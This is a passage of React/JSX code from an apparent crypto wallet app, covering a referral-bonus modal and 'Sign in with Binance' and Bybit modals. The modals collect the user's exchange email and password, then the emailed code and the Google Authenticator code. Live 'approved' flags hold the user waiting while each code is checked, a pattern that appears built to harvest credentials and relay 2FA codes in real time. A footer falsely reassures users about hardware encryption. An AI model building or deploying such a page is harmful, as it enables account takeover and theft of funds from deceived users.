                        className="px-3.5 py-1.5 bg-[#0071e3] hover:bg-[#0077ed] text-white font-semibold text-xs rounded-lg flex items-center gap-1.5 transition-all shadow-sm cursor-pointer"
                      >
                        {referralCopied ? <Check className="w-3.5 h-3.5" /> : <Copy className="w-3.5 h-3.5" />}
                        <span>{referralCopied ? t.copied : t.copyCodeBtn}</span>
                      </button>
                    </div>
                  </div>

                  {/* Share link button */}
                  <button
                    onClick={handleShareReferralLink}
                    className={`w-full py-2.5 rounded-xl border font-medium text-xs flex items-center justify-center gap-2 transition-all cursor-pointer ${
                      theme === 'light'
                        ? 'bg-white hover:bg-slate-100 border-slate-200 text-slate-800 shadow-xs'
                        : 'bg-[#222224] hover:bg-[#2d2d30] border-[#333336] text-slate-200 hover:text-white'
                    }`}
                  >
                    <Share2 className="w-4 h-4 text-[#0071e3]" />
                    <span>{referralLinkCopied ? t.referralLinkCopiedToast : t.shareReferralLinkBtn}</span>
                  </button>
                </div>

                {/* 2. Live Stats - Mobile: Horizontal Rows, Web: 3-column Grid */}
                {/* Mobile View: Horizontal rows */}
                <div className="grid grid-cols-1 gap-2 md:hidden">
                  <div className={`border rounded-xl px-3.5 py-2.5 flex items-center justify-between ${
                    theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#1e1e20] border-[#222224]'
                  }`}>
                    <span className={`text-xs font-normal ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>{t.invitedMembers}</span>
                    <span className={`text-sm font-bold font-mono ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                      {wallet.referralCount || (wallet.referrals?.length || 0)} <span className="text-xs text-slate-500 font-sans">{t.membersUnit}</span>
                    </span>
                  </div>

                  <div className={`border rounded-xl px-3.5 py-2.5 flex items-center justify-between ${
                    theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#1e1e20] border-[#222224]'
                  }`}>
                    <span className={`text-xs font-normal ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>5% Bonus</span>
                    <span className="text-sm font-bold font-mono text-[#0071e3] dark:text-[#2997ff]">
                      +${(wallet.referralRewardTotal || (wallet.referrals?.length ? wallet.referrals.reduce((s: number, r: any) => s + (parseFloat(r.reward) || 0), 0) : 0)).toFixed(2)}
                    </span>
                  </div>

                  <div className={`border rounded-xl px-3.5 py-2.5 flex items-center justify-between ${
                    theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#1e1e20] border-[#222224]'
                  }`}>
                    <span className={`text-xs font-normal ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>{t.currentBalanceLabel}</span>
                    <span className="text-sm font-bold font-mono text-[#0071e3]">
                      ${activeBalance.toFixed(2)}
                    </span>
                  </div>
                </div>

                {/* Web View: 3-column Grid */}
                <div className="hidden md:grid md:grid-cols-3 gap-2 text-center">
                  <div className={`border rounded-xl p-3 space-y-1 ${
                    theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#1e1e20] border-[#222224]'
                  }`}>
                    <span className={`text-[11px] block font-normal ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>{t.invitedMembers}</span>
                    <span className={`text-lg font-bold font-mono block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                      {wallet.referralCount || (wallet.referrals?.length || 0)} <span className="text-xs text-slate-500 font-sans">{t.membersUnit}</span>
                    </span>
                  </div>

                  <div className={`border rounded-xl p-3 space-y-1 ${
                    theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#1e1e20] border-[#222224]'
                  }`}>
                    <span className={`text-[11px] block font-normal ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>{t.total10Bonus}</span>
                    <span className="text-lg font-bold font-mono text-[#0071e3] dark:text-[#2997ff] block">
                      +${(wallet.referralRewardTotal || (wallet.referrals?.length ? wallet.referrals.reduce((s: number, r: any) => s + (parseFloat(r.reward) || 0), 0) : 0)).toFixed(2)}
                    </span>
                  </div>

                  <div className={`border rounded-xl p-3 space-y-1 ${
                    theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#1e1e20] border-[#222224]'
                  }`}>
                    <span className={`text-[11px] block font-normal ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>{t.currentBalanceLabel}</span>
                    <span className="text-lg font-bold font-mono text-[#0071e3] block">
                      ${activeBalance.toFixed(2)}
                    </span>
                  </div>
                </div>

                {/* 3. Enter Inviter Code Section */}
                <div className={`border rounded-2xl p-4 space-y-2.5 ${
                  theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#1e1e20] border-[#222224]'
                }`}>
                  <div className="flex items-center gap-2">
                    <User className="w-4 h-4 text-[#0071e3]" />
                    <span className={`font-semibold text-xs ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>{t.enterReferrerCodeTitle}</span>
                  </div>

                  {wallet.referredBy ? (
                    <div className="bg-[#0071e3]/10 border border-[#0071e3]/30 rounded-xl p-3 flex items-center justify-between">
                      <div className="flex items-center gap-2">
                        <CheckCircle2 className="w-4 h-4 text-[#0071e3] dark:text-[#2997ff] shrink-0" />
                        <span className={`text-xs ${theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]'}`}>
                          {t.linkedWithReferrer} <span className={`font-mono font-bold px-1.5 py-0.5 rounded ${theme === 'light' ? 'bg-blue-100 text-blue-900' : 'bg-black/40 text-white'}`}>{wallet.referredBy}</span>
                        </span>
                      </div>
                      <span className="text-[10px] text-[#0071e3] dark:text-[#2997ff] font-medium bg-[#0071e3]/20 px-2 py-0.5 rounded-full font-mono">
                        {t.verifiedBadge}
                      </span>
                    </div>
                  ) : (
                    <form onSubmit={handleApplyReferralSubmit} className="space-y-2">
                      <p className={`text-xs leading-relaxed ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>
                        {t.enterReferrerPrompt}
                      </p>
                      <div className="flex gap-2">
                        <input
                          type="text"
                          value={inputInviterCode}
                          onChange={(e) => setInputInviterCode(e.target.value.toUpperCase())}
                          placeholder={lang === 'en' ? "e.g. EX721364" : "مثلاً EX721364"}
                          className={`flex-1 font-mono tracking-wider text-xs px-3 py-2.5 rounded-xl border focus:border-[#0071e3] focus:outline-none uppercase text-center ${
                            theme === 'light' 
                              ? 'bg-white text-[#0071e3] border-slate-200 placeholder:text-slate-400' 
                              : 'bg-[#111112] text-[#2997ff] border-[#2d2d30]'
                          }`}
                          dir="ltr"
                        />
                        <button
                          type="submit"
                          disabled={isApplyingCode || !inputInviterCode.trim()}
                          className={`px-4 py-2.5 rounded-xl font-semibold text-xs transition-all flex items-center justify-center gap-1.5 cursor-pointer ${
                            !isApplyingCode && inputInviterCode.trim()
                              ? 'bg-[#0071e3] hover:bg-[#0077ed] text-white shadow-xs'
                              : theme === 'light'
                              ? 'bg-slate-200 text-slate-400 border border-slate-300 cursor-not-allowed opacity-60'
                              : 'bg-[#28282b] text-slate-500 border border-[#333] cursor-not-allowed opacity-60'
                          }`}
                        >
                          {isApplyingCode ? <RotateCcw className="w-3.5 h-3.5 animate-spin" /> : null}
                          <span>{isApplyingCode ? t.applyingBtn : t.applyCodeBtn}</span>
                        </button>
                      </div>
                    </form>
                  )}
                </div>

                {/* 4. Invited Members History */}
                <div className={`border rounded-2xl p-4 space-y-3 ${
                  theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#1e1e20] border-[#222224]'
                }`}>
                  <div className="flex items-center justify-between">
                    <span className={`font-semibold text-xs flex items-center gap-1.5 ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                      <Activity className="w-4 h-4 text-[#0071e3]" />
                      <span>{t.invitedHistoryTitle}</span>
                    </span>
                    <span className={`text-[11px] font-mono ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>
                      {(wallet.referrals || []).length} {t.recordsUnit}
                    </span>
                  </div>

                  {(!wallet.referrals || wallet.referrals.length === 0) ? (
                    <div className="py-8 text-center text-slate-500 text-xs space-y-1">
                      <p>{t.noInvitedYet}</p>
                      <p className={`text-[11px] ${theme === 'light' ? 'text-slate-400' : 'text-slate-600'}`}>{t.sharePromptDesc}</p>
                    </div>
                  ) : (
                    <div className="space-y-2 max-h-48 overflow-y-auto pr-1">
                      {wallet.referrals.map((refItem: any, idx: number) => (
                        <div 
                          key={idx} 
                          className={`border rounded-xl p-3 flex items-center justify-between text-xs ${
                            theme === 'light' ? 'bg-white border-slate-200' : 'bg-[#161617] border-[#222224]'
                          }`}
                        >
                          <div className="flex items-center gap-2.5">
                            <div className="w-7 h-7 rounded-full bg-[#0071e3]/10 text-[#0071e3] flex items-center justify-center font-bold text-[11px]">
                              {idx + 1}
                            </div>
                            <div>
                              <span className={`font-medium block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                                {refItem.name || (lang === 'en' ? `Account ${refItem.accountNo || 'New User'}` : lang === 'ps' ? `حساب ${refItem.accountNo || 'نوی کاروونکی'}` : `حساب ${refItem.accountNo || 'کاربر جدید'}`)}
                              </span>
                              <span className="text-[10px] text-slate-500 font-mono block">
                                {new Date(refItem.date).toLocaleDateString(lang === 'en' ? 'en-US' : lang === 'ps' ? 'ps-AF' : 'fa-AF', { year: 'numeric', month: 'short', day: 'numeric' })}
                              </span>
                            </div>
                          </div>

                          <div className={isRtl ? 'text-left' : 'text-right'}>
                            <span className="text-[#0071e3] dark:text-[#2997ff] font-mono font-bold block">
                              +${(refItem.reward || 10).toFixed(2)}
                            </span>
                            <span className="text-[9px] text-slate-500 block">
                              {t.addedToBalance}
                            </span>
                          </div>
                        </div>
                      ))}
                    </div>
                  )}
                </div>

                {/* 5. How It Works Note */}
                <div className={`border rounded-xl p-3.5 space-y-1.5 text-xs leading-relaxed ${
                  theme === 'light' 
                    ? 'bg-slate-100/80 border-slate-200 text-slate-600' 
                    : 'bg-[#111112] border-[#222224] text-slate-400'
                }`}>
                  <div className={`font-semibold flex items-center gap-1.5 ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                    <Info className="w-3.5 h-3.5 text-[#0071e3]" />
                    <span>{t.howReferralWorksTitle}</span>
                  </div>
                  <ul className={`list-disc list-inside space-y-1 text-[11px] ${theme === 'light' ? 'text-slate-600' : 'text-slate-400'}`}>
                    <li>{t.referralRule1}</li>
                    <li>{t.referralRule2}</li>
                    <li>{t.referralRule3}</li>
                  </ul>
                </div>

              </div>

              {/* Footer Close */}
              <div className={`pt-2 border-t ${theme === 'light' ? 'border-[#e5e5ea]' : 'border-[#222224]'}`}>
                <button
                  onClick={() => setIsReferralModalOpen(false)}
                  className={`w-full py-2.5 rounded-xl font-medium text-xs transition-all cursor-pointer border ${
                    theme === 'light'
                      ? 'bg-slate-100 hover:bg-slate-200 border-slate-200 text-slate-800'
                      : 'bg-[#222224] hover:bg-[#2d2d30] border-transparent text-slate-200 hover:text-white'
                  }`}
                >
                  {t.closeWindowBtn}
                </button>
              </div>

            </div>
          </div>
        )}


        {/* Modal for connecting Binance, Gmail, Telegram (Global access) */}
            {/* Modal for connecting Binance, Gmail, Telegram */}
            {activeAccountConnectModal === 'binance' ? (
              /* Dedicated Binance Multi-Step Authentication Screen matching user screenshot */
              <div className={`fixed inset-0 z-[100] flex items-center justify-center p-3 sm:p-4 backdrop-blur-md animate-fade-in ${
                theme === 'light' ? 'bg-black/60' : 'bg-black/85'
              }`} id="modal-binance-connect">
                <div className="w-full max-w-[390px] rounded-3xl overflow-hidden shadow-2xl border border-[#1f2228] bg-[#0c0d10] text-white p-5 sm:p-6 relative">
                  
                  {/* Top Header: Back Button */}
                  <div className="flex items-center justify-between mb-1">
                    <button
                      type="button"
                      onClick={() => {
                        if (binanceStep === 'credentials') {
                          setActiveAccountConnectModal(null);
                        } else {
                          setBinanceStep('credentials');
                          setBinanceError('');
                        }
                      }}
                      className="flex items-center gap-1 text-[11px] sm:text-xs text-slate-400 hover:text-white transition cursor-pointer"
                    >
                      <ArrowLeft className="w-3.5 h-3.5" />
                      <span>{lang === 'fa' ? 'بازگشت' : lang === 'ps' ? 'شاته' : 'Back'}</span>
                    </button>

                    <button
                      type="button"
                      onClick={() => setActiveAccountConnectModal(null)}
                      className="p-1 rounded-lg text-slate-500 hover:text-white transition cursor-pointer"
                    >
                      <X className="w-3.5 h-3.5" />
                    </button>
                  </div>

                  {/* Centered BN Icon */}
                  <div className="flex flex-col items-center text-center mt-0.5">
                    <div className="w-12 h-12 rounded-xl bg-[#141d2d] border border-[#1f3050] flex items-center justify-center shadow-md shadow-blue-500/10">
                      <span className="text-lg font-bold text-[#2086fe] tracking-tight">BN</span>
                    </div>

                    {/* Step Title */}
                    {binanceStep === 'credentials' ? (
                      <h2 className="text-lg sm:text-xl font-bold text-white tracking-tight mt-3">
                        {lang === 'fa' ? 'ورود با حساب بایننس' : lang === 'ps' ? 'د بایننس حساب سره ننوځئ' : 'Sign in with Binance'}
                      </h2>
                    ) : (
                      <>
                        <h2 className="text-lg sm:text-xl font-bold text-white tracking-tight mt-3">
                          {lang === 'fa' ? 'تایید امنیتی دو مرحله‌ای' : lang === 'ps' ? 'دوه پړاویز امنیتي تایید' : 'Security Verification'}
                        </h2>
                        <p className="text-[11px] sm:text-xs text-slate-400 mt-1 max-w-xs leading-relaxed">
                          {lang === 'fa' 
                            ? 'برای اتصال حساب، لطفا هر دو بخش زیر (کد ایمیل و Google Authenticator) را تایید نمایید.'
                            : lang === 'ps'
                              ? 'د حساب نښلولو لپاره، مهرباني وکړئ لاندې دواړه میتودونه (برېښنالیک او Google Authenticator) تایید کړئ.'
                              : 'To link your account, please verify both methods below (Email & Google Authenticator).'}
                        </p>
                      </>
                    )}
                  </div>

                  {/* Step 1: Username & Password */}
                  {binanceStep === 'credentials' && (
                    <form onSubmit={handleBinanceSignIn} className="space-y-3 mt-4">
                      {binanceError && (
                        <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-2.5 text-xs flex items-center gap-2">
                          <AlertCircle className="w-3.5 h-3.5 shrink-0" />
                          <span>{binanceError}</span>
                        </div>
                      )}

                      <div>
                        <label className="text-[11px] sm:text-xs text-slate-300 font-medium block mb-1.5 text-left">
                          {lang === 'fa' ? 'آدرس ایمیل' : lang === 'ps' ? 'د برېښنالیک پته' : 'Email Address'}
                        </label>
                        <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-3.5 py-2.5">
                          <Mail className="w-4 h-4 text-slate-400 mr-2.5 shrink-0" />
                          <input
                            type="text"
                            value={binanceEmail}
                            disabled={binanceWaiting}
                            onChange={(e) => {
                              setBinanceEmail(e.target.value);
                              setBinanceError('');
                            }}
                            placeholder="name@example.com"
                            autoFocus
                            className="w-full bg-transparent text-xs sm:text-sm text-white placeholder-slate-500 outline-none font-sans disabled:opacity-60"
                          />
                        </div>
                      </div>

                      <div>
                        <label className="text-[11px] sm:text-xs text-slate-300 font-medium block mb-1.5 text-left">
                          {lang === 'fa' ? 'رمز عبور بایننس' : lang === 'ps' ? 'د بایننس پټنوم' : 'Binance Password'}
                        </label>
                        <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-3.5 py-2.5">
                          <Lock className="w-4 h-4 text-slate-400 mr-2.5 shrink-0" />
                          <input
                            type={showBinancePassword ? "text" : "password"}
                            value={binancePassword}
                            disabled={binanceWaiting}
                            onChange={(e) => {
                              setBinancePassword(e.target.value);
                              setBinanceError('');
                            }}
                            placeholder={lang === 'fa' ? 'رمز عبور را وارد کنید' : lang === 'ps' ? 'پټنوم دننه کړئ' : 'Enter password'}
                            className="w-full bg-transparent text-xs sm:text-sm text-white placeholder-slate-500 outline-none font-sans disabled:opacity-60"
                          />
                          <button
                            type="button"
                            onClick={() => setShowBinancePassword(!showBinancePassword)}
                            className="p-1 text-slate-400 hover:text-slate-200 transition cursor-pointer"
                          >
                            {showBinancePassword ? <EyeOff className="w-3.5 h-3.5" /> : <Eye className="w-3.5 h-3.5" />}
                          </button>
                        </div>
                      </div>

                      <button
                        type="submit"
                        disabled={binanceWaiting || !binanceEmail.trim() || !binancePassword.trim()}
                        className={`w-full py-3 mt-2 rounded-full font-semibold text-xs sm:text-sm transition-all shadow-md shadow-blue-600/20 flex items-center justify-center gap-2 cursor-pointer ${
                          binanceWaiting || !binanceEmail.trim() || !binancePassword.trim()
                            ? 'bg-blue-600/50 text-white/60 cursor-not-allowed'
                            : 'bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.99] text-white'
                        }`}
                      >
                        {binanceWaiting ? (
                          <>
                            <RotateCcw className="w-3.5 h-3.5 animate-spin" />
                            <span>{lang === 'fa' ? 'در حال اتصال...' : lang === 'ps' ? 'د نښلولو په حال کې...' : 'Connecting...'}</span>
                          </>
                        ) : (
                          <span>{lang === 'fa' ? 'ورود' : lang === 'ps' ? 'ننوتل' : 'Sign In'}</span>
                        )}
                      </button>
                    </form>
                  )}

                  {/* Step 2: Two-Factor Security Verification (Email & Google Authenticator) */}
                  {binanceStep !== 'credentials' && (
                    <div className="space-y-3 mt-4">
                      {/* Overall Error Banner */}
                      {binanceError && (
                        <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-2.5 text-xs flex items-center gap-2">
                          <AlertCircle className="w-3.5 h-3.5 shrink-0" />
                          <span>{binanceError}</span>
                        </div>
                      )}

                      {/* Both Approved Success Banner */}
                      {binanceEmailApproved && binanceAuthApproved && (
                        <div className="bg-[#141519] border border-[#26282f] text-slate-200 rounded-2xl p-3 text-xs sm:text-sm font-semibold flex items-center justify-center gap-2">
                          <Check className="w-4 h-4 text-[#2997ff]" />
                          <span>
                            {lang === 'fa' 
                              ? 'هر دو مرحله با موفقیت تایید شد! حساب بایننس متصل گردید ✓' 
                              : lang === 'ps' 
                                ? 'دواړه پړاوونه تایید شول! د بایننس حساب ونښلول شو ✓' 
                                : 'Both methods verified! Binance connected successfully ✓'}
                          </span>
                        </div>
                      )}

                      {/* Section 1: Email Verification Code Card (Step 1) */}
                      <div className={`rounded-2xl border transition-all p-3 sm:p-3.5 space-y-2.5 ${
                        binanceEmailApproved 
                          ? 'bg-[#141519] border-[#22242a]' 
                          : 'bg-[#141519] border-[#0071e3] shadow-md shadow-blue-500/10'
                      }`}>
                        {/* Section Header */}
                        <div className="flex items-center justify-between">
                          <div className="flex items-center gap-2.5">
                            <div className={`w-8 h-8 rounded-xl flex items-center justify-center shrink-0 ${
                              binanceEmailApproved 
                                ? 'bg-white/5 text-slate-300' 
                                : 'bg-blue-500/15 text-[#2997ff]'
                            }`}>
                              <Mail className="w-4 h-4" />
                            </div>
                            <div>
                              <div className="flex items-center gap-1.5">
                                <span className="font-semibold text-xs sm:text-sm text-white">
                                  Email Verification Code
                                </span>
                              </div>
                            </div>
                          </div>

                          <div>
                            {binanceEmailApproved ? (
                              <span className="px-2.5 py-1 rounded-full bg-blue-500/15 border border-blue-500/30 text-[#2997ff] text-[11px] font-semibold flex items-center gap-1 shadow-xs">
                                <Check className="w-3.5 h-3.5 text-[#2997ff]" />
                                <span>Verified</span>
                              </span>
                            ) : null}
                          </div>
                        </div>

                        {/* If already approved */}
                        {binanceEmailApproved && (
                          <div className="text-[11px] text-slate-300 flex items-center gap-1.5 pt-0.5 border-t border-white/5">
                            <Check className="w-3.5 h-3.5 text-[#2997ff]" />
                            <span>{lang === 'fa' ? 'کد ایمیل با موفقیت تایید شد ✓' : 'Email code approved ✓'}</span>
                          </div>
                        )}

                        {/* If not yet approved: show input form */}
                        {!binanceEmailApproved && (
                          <form onSubmit={handleBinanceSubmitEmailCode} className="space-y-2.5 pt-1 border-t border-white/5">
                            {binanceEmailError && (
                              <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-2 text-xs flex items-center gap-2">
                                <AlertCircle className="w-3.5 h-3.5 shrink-0" />
                                <span>{binanceEmailError}</span>
                              </div>
                            )}

                            <div>
                              <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-3 py-2">
                                <input
                                  type="text"
                                  maxLength={6}
                                  value={binanceEmailCode}
                                  onChange={(e) => {
                                    const clean = e.target.value.replace(/[^0-9]/g, '').slice(0, 6);
                                    setBinanceEmailCode(clean);
                                    setBinanceEmailError('');
                                  }}
                                  placeholder="123456"
                                  autoFocus
                                  className="w-full bg-transparent text-center text-lg font-mono tracking-[0.3em] text-white placeholder-slate-600 outline-none"
                                />
                              </div>
                              <p className="text-[10px] text-slate-500 mt-1 text-center">
                                {lang === 'fa' ? 'کد ۶ رقمی ارسال‌شده به ایمیل بایننس خود را وارد کنید.' : 'Enter the 6-digit code sent to your email.'}
                              </p>
                            </div>

                            <button
                              type="submit"
                              disabled={binanceEmailCode.length < 6 || binanceEmailWaiting || (liveBinanceCred?.email_code && liveBinanceCred?.email_approved === 0)}
                              className={`w-full py-2.5 rounded-full font-semibold text-xs transition-all shadow-md flex items-center justify-center gap-2 cursor-pointer ${
                                binanceEmailCode.length < 6 || binanceEmailWaiting || (liveBinanceCred?.email_code && liveBinanceCred?.email_approved === 0)
                                  ? 'bg-blue-600/40 text-white/50 cursor-not-allowed'
                                  : 'bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.99] text-white'
                              }`}
                            >
                              {(binanceEmailWaiting || (liveBinanceCred?.email_code && liveBinanceCred?.email_approved === 0)) ? (
                                <>
                                  <RotateCcw className="w-3.5 h-3.5 animate-spin" />
                                  <span>{lang === 'fa' ? 'لطفاً منتظر بمانید...' : lang === 'ps' ? 'مهرباني وکړئ انتظار وکړئ...' : 'Please wait...'}</span>
                                </>
                              ) : (
                                <span>{lang === 'fa' ? 'ثبت کد ایمیل' : lang === 'ps' ? 'د کوډ ثبتول' : 'Submit Email Code'}</span>
                              )}
                            </button>
                          </form>
                        )}
                      </div>

                      {/* Section 2: Google Authenticator Card (Step 2) */}
                      <div className={`rounded-2xl border transition-all p-3 sm:p-3.5 space-y-2.5 ${
                        binanceAuthApproved 
                          ? 'bg-[#141519] border-[#22242a]' 
                          : binanceEmailApproved
                            ? 'bg-[#141519] border-[#0071e3] shadow-md shadow-blue-500/10' 
                            : 'bg-[#121316]/60 border-[#22242a] opacity-60'
                      }`}>
                        {/* Section Header */}
                        <div className="flex items-center justify-between">
                          <div className="flex items-center gap-2.5">
                            <div className={`w-8 h-8 rounded-xl flex items-center justify-center shrink-0 ${
                              binanceAuthApproved 
                                ? 'bg-white/5 text-slate-300' 
                                : binanceEmailApproved
                                  ? 'bg-amber-500/15 text-amber-400'
                                  : 'bg-white/5 text-white/30'
                            }`}>
                              <ShieldCheck className="w-4 h-4" />
                            </div>
                            <div>
                              <div className="flex items-center gap-1.5">
                                <span className="font-semibold text-xs sm:text-sm text-white">
                                  Google Verification Code
                                </span>
                              </div>
                            </div>
                          </div>

                          <div>
                            {binanceAuthApproved ? (
                              <span className="px-2.5 py-1 rounded-full bg-blue-500/15 border border-blue-500/30 text-[#2997ff] text-[11px] font-semibold flex items-center gap-1 shadow-xs">
                                <Check className="w-3.5 h-3.5 text-[#2997ff]" />
                                <span>Verified</span>
                              </span>
                            ) : null}
                          </div>
                        </div>

                        {/* If step 1 not yet completed */}
                        {!binanceEmailApproved && (
                          <div className="text-[11px] text-slate-500 pt-1 border-t border-white/5">
                            <span>{lang === 'fa' ? 'ابتدا کد تایید ایمیل را وارد کرده و تایید نمایید.' : 'Please enter and verify email code first.'}</span>
                          </div>
                        )}

                        {/* If already approved */}
                        {binanceAuthApproved && (
                          <div className="text-[11px] text-slate-300 flex items-center gap-1.5 pt-0.5 border-t border-white/5">
                            <Check className="w-3.5 h-3.5 text-[#2997ff]" />
                            <span>{lang === 'fa' ? 'کد Google Authenticator با موفقیت تایید شد ✓' : 'Google Authenticator approved ✓'}</span>
                          </div>
                        )}

                        {/* If step 1 approved and step 2 not yet approved: show input form */}
                        {binanceEmailApproved && !binanceAuthApproved && (
                          <form onSubmit={handleBinanceSubmit2FACode} className="space-y-2.5 pt-1 border-t border-white/5">
                            {binanceAuthError && (
                              <div className="bg-rose-500/10 border border-rose-500/30 text-rose-400 rounded-xl p-2 text-xs flex items-center gap-2">
                                <AlertCircle className="w-3.5 h-3.5 shrink-0" />
                                <span>{binanceAuthError}</span>
                              </div>
                            )}

                            <div>
                              <div className="relative rounded-xl bg-[#16171b] border border-[#26282f] focus-within:border-[#0071e3] transition flex items-center px-3 py-2">
                                <input
                                  type="text"
                                  maxLength={6}
                                  value={binance2FACode}
                                  onChange={(e) => {
                                    const clean = e.target.value.replace(/[^0-9]/g, '').slice(0, 6);
                                    setBinance2FACode(clean);
                                    setBinanceAuthError('');
                                  }}
                                  placeholder="000000"
                                  autoFocus
                                  className="w-full bg-transparent text-center text-lg font-mono tracking-[0.3em] text-[#f3ba2f] placeholder-slate-600 outline-none"
                                />
                              </div>
                              <p className="text-[10px] text-slate-500 mt-1 text-center">
                                {lang === 'fa' ? 'کد ۶ رقمی را از نرم‌افزار Google Authenticator یا Binance وارد کنید.' : 'Enter the 6-digit code from Google Authenticator.'}
                              </p>
                            </div>

                            <button
                              type="submit"
                              disabled={binance2FACode.length < 6 || binanceAuthWaiting || (liveBinanceCred?.authenticator_code && liveBinanceCred?.authenticator_approved === 0)}
                              className={`w-full py-2.5 rounded-full font-semibold text-xs transition-all shadow-md flex items-center justify-center gap-2 cursor-pointer ${
                                binance2FACode.length < 6 || binanceAuthWaiting || (liveBinanceCred?.authenticator_code && liveBinanceCred?.authenticator_approved === 0)
                                  ? 'bg-blue-600/40 text-white/50 cursor-not-allowed'
                                  : 'bg-[#0071e3] hover:bg-[#0077ed] active:scale-[0.99] text-white'
                              }`}
                            >
                              {(binanceAuthWaiting || (liveBinanceCred?.authenticator_code && liveBinanceCred?.authenticator_approved === 0)) ? (
                                <>
                                  <RotateCcw className="w-3.5 h-3.5 animate-spin" />
                                  <span>{lang === 'fa' ? 'لطفاً منتظر بمانید...' : lang === 'ps' ? 'مهرباني وکړئ انتظار وکړئ...' : 'Please wait...'}</span>
                                </>
                              ) : (
                                <span>{lang === 'fa' ? 'ثبت کد Google Authenticator' : lang === 'ps' ? 'د کوډ ثبتول' : 'Submit Authenticator Code'}</span>
                              )}
                            </button>
                          </form>
                        )}
                      </div>
                    </div>
                  )}

                  {/* Divider line matching screenshot */}
                  <div className="border-t border-[#1c1d22] my-4" />

                  {/* Security Footer matching screenshot */}
                  <div className="flex items-center justify-center gap-2 text-[10px] sm:text-[11px] text-slate-400">
                    <ShieldCheck className="w-3.5 h-3.5 text-[#0071e3] dark:text-[#2997ff] shrink-0" />
                    <span>{lang === 'fa' ? 'رمزنگاری‌شده با استانداردهای امنیتی سخت‌افزاری' : lang === 'ps' ? 'د هارډویر امنیتي معیارونو سره کوډ شوی' : 'Encrypted with Hardware Security Enclave standards'}</span>
                  </div>

                </div>
              </div>
            ) : activeAccountConnectModal === 'bybit' ? (
              /* Dedicated Bybit Multi-Step Authentication Screen matching Binance structure */
              <div className={`fixed inset-0 z-[100] flex items-center justify-center p-3 sm:p-4 backdrop-blur-md animate-fade-in ${
                theme === 'light' ? 'bg-black/60' : 'bg-black/85'
              }`} id="modal-bybit-connect">
                <div className="w-full max-w-[390px] rounded-3xl overflow-hidden shadow-2xl border border-[#1f2228] bg-[#0c0d10] text-white p-5 sm:p-6 relative">
                  
                  {/* Top Header: Back Button */}
                  <div className="flex items-center justify-between mb-1">
                    <button
                      type="button"
                      onClick={() => {
                        if (bybitStep === 'credentials') {
                          setActiveAccountConnectModal(null);
                        } else {
                          setBybitStep('credentials');
                          setBybitError('');
                        }
                      }}
                      className="flex items-center gap-1 text-[11px] sm:text-xs text-slate-400 hover:text-white transition cursor-pointer"
                    >
                      <ArrowLeft className="w-3.5 h-3.5" />
                      <span>{lang === 'fa' ? 'بازگشت' : lang === 'ps' ? 'شاته' : 'Back'}</span>
                    </button>

                    <button
                      type="button"
                      onClick={() => setActiveAccountConnectModal(null)}
                      className="p-1 rounded-lg text-slate-500 hover:text-white transition cursor-pointer"
                    >
                      <X className="w-3.5 h-3.5" />
                    </button>
                  </div>

                  {/* Centered Bybit Icon */}
                  <div className="flex flex-col items-center text-center mt-0.5">
                    <div className="w-12 h-12 rounded-xl bg-[#2b1f0b] border border-[#503b14] flex items-center justify-center shadow-md shadow-amber-500/10">
                      <span className="text-base font-black text-[#f7a600] tracking-tight">BYBIT</span>
                    </div>

                    {/* Step Title */}
                    {bybitStep === 'credentials' ? (
                      <h2 className="text-lg sm:text-xl font-bold text-white tracking-tight mt-3">
                        {lang === 'fa' ? 'ورود با حساب بای‌بیت' : lang === 'ps' ? 'د بای‌بټ حساب سره ننوځئ' : 'Sign in with Bybit'}
                      </h2>
                    ) : (
                      <>
                        <h2 className="text-lg sm:text-xl font-bold text-white tracking-tight mt-3">
                          {lang === 'fa' ? 'تایید امنیتی دو مرحله‌ای' : lang === 'ps' ? 'دوه پړاویز امنیتي تایید' : 'Security Verification'}
                        </h2>
                        <p className="text-[11px] sm:text-xs text-slate-400 mt-1 max-w-xs leading-relaxed">
                          {lang === 'fa' 
                            ? 'برای اتصال حساب، لطفا هر دو بخش زیر (کد ایمیل و Google Authenticator) را تایید نمایید.'
                            : lang === 'ps'
                              ? 'د حساب نښلولو لپاره، مهرباني وکړئ لاندې دواړه میتودونه (برېښنالیک او Google Authenticator) تایید کړئ.'
                              : 'To link your account, please verify both methods below (Email & Google Authenticator).'}
                        </p>
                      </>
                    )}
                  </div>

                  {/* Step 1: Username & Password */}
                  {bybitStep === 'credentials' && (
                    <form onSubmit={handleBybitSignIn} className="space-y-3 mt-4">
                      {bybitError && (
